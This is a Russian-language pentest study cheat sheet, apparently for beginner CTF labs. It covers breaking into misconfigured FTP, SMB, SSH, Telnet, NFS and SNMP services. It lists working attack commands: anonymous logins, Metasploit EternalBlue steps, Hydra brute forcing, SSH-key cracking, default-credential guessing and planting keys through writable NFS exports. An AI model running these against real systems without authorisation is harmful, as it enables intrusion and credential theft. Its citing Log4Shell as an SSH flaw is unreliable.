# Easy 03: Сетевые сервисы — FTP, SMB, SSH, Telnet

## Философия
Эти сервисы взламываются не через "эксплойт", а через **неправильную настройку доступа**: анонимный вход разрешён там, где не должен быть, или используется древний протокол без шифрования вообще.

---

## 1. FTP (порт 21)

```bash
ftp IP
# логин: anonymous
# пароль: пустой или любой email
```
Если зашёл:
```
ls -la
get важный_файл.txt
mget *
```
**Проверка версии на эксплойт:**
```bash
nmap -sV -p 21 IP
searchsploit vsftpd
searchsploit proftpd
```

---

## 2. SMB (порты 139/445)

```bash
smbclient -L //IP/ -N          # список шар без пароля
enum4linux -a IP                 # полная энумерация: пользователи, шары, ОС
smbmap -H IP
```
**Подключение к найденной шаре:**
```bash
smbclient //IP/share_name -N
smb: \> ls
smb: \> get file.txt
```
**Известные критичные уязвимости SMB:**
```bash
nmap --script smb-vuln-ms17-010 -p 445 IP   # EternalBlue
```
Если уязвим:
```
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 > set RHOSTS IP
msf6 > exploit
```

---

## 3. SSH (порт 22)

**Ищем не эксплойт, а слабые/утёкшие учётные данные:**
```bash
# Если найден приватный ключ (в бэкапе, на FTP, в репозитории)
chmod 600 id_rsa
ssh -i id_rsa user@IP

# Если ключ зашифрован
ssh2john id_rsa > hash.txt
john --wordlist=rockyou.txt hash.txt

# Брутфорс при наличии списка пользователей
hydra -L users.txt -P rockyou.txt ssh://IP -t 4
```
**Проверка версии на CVE (например Log4Shell в некоторых сборках, устаревший OpenSSH):**
```bash
searchsploit openssh <версия>
```

---

## 4. Telnet (порт 23)

**Небезопасный протокол по своей природе — трафик передаётся открытым текстом.**
```bash
telnet IP
```
Пробуй дефолтные креды роутеров/IoT-устройств: `admin:admin`, `root:root`, `admin:1234`. Если сервис отвечает баннером — ищи модель устройства и её дефолтные креды в интернете.

---

## 5. NFS (порты 111/2049)

```bash
showmount -e IP                  # список экспортов
mkdir /tmp/nfs
mount -t nfs IP:/share /tmp/nfs -o nolock
ls -la /tmp/nfs
```
Если экспорт разрешает запись — можно подложить файлы (например, публичный SSH-ключ в `authorized_keys` пользователя, если структура директорий видна).

---

## 6. SNMP (порт 161/UDP)

```bash
snmpwalk -c public -v1 IP
onesixtyone -c community_strings.txt IP
```
Часто содержит версии ПО, список процессов, иногда — пароли в plaintext (старые конфигурации).

---

## Чек-лист по сетевым сервисам
```
1. Любой открытый порт → nmap -sV для точной версии
2. FTP/SMB/NFS → всегда проверяй анонимный/безпарольный доступ первым делом
3. SMB → enum4linux -a + проверка на MS17-010
4. SSH → ищи утёкшие ключи вместо брутфорса пароля
5. Telnet/SNMP → пробуй дефолтные креды по модели устройства
```
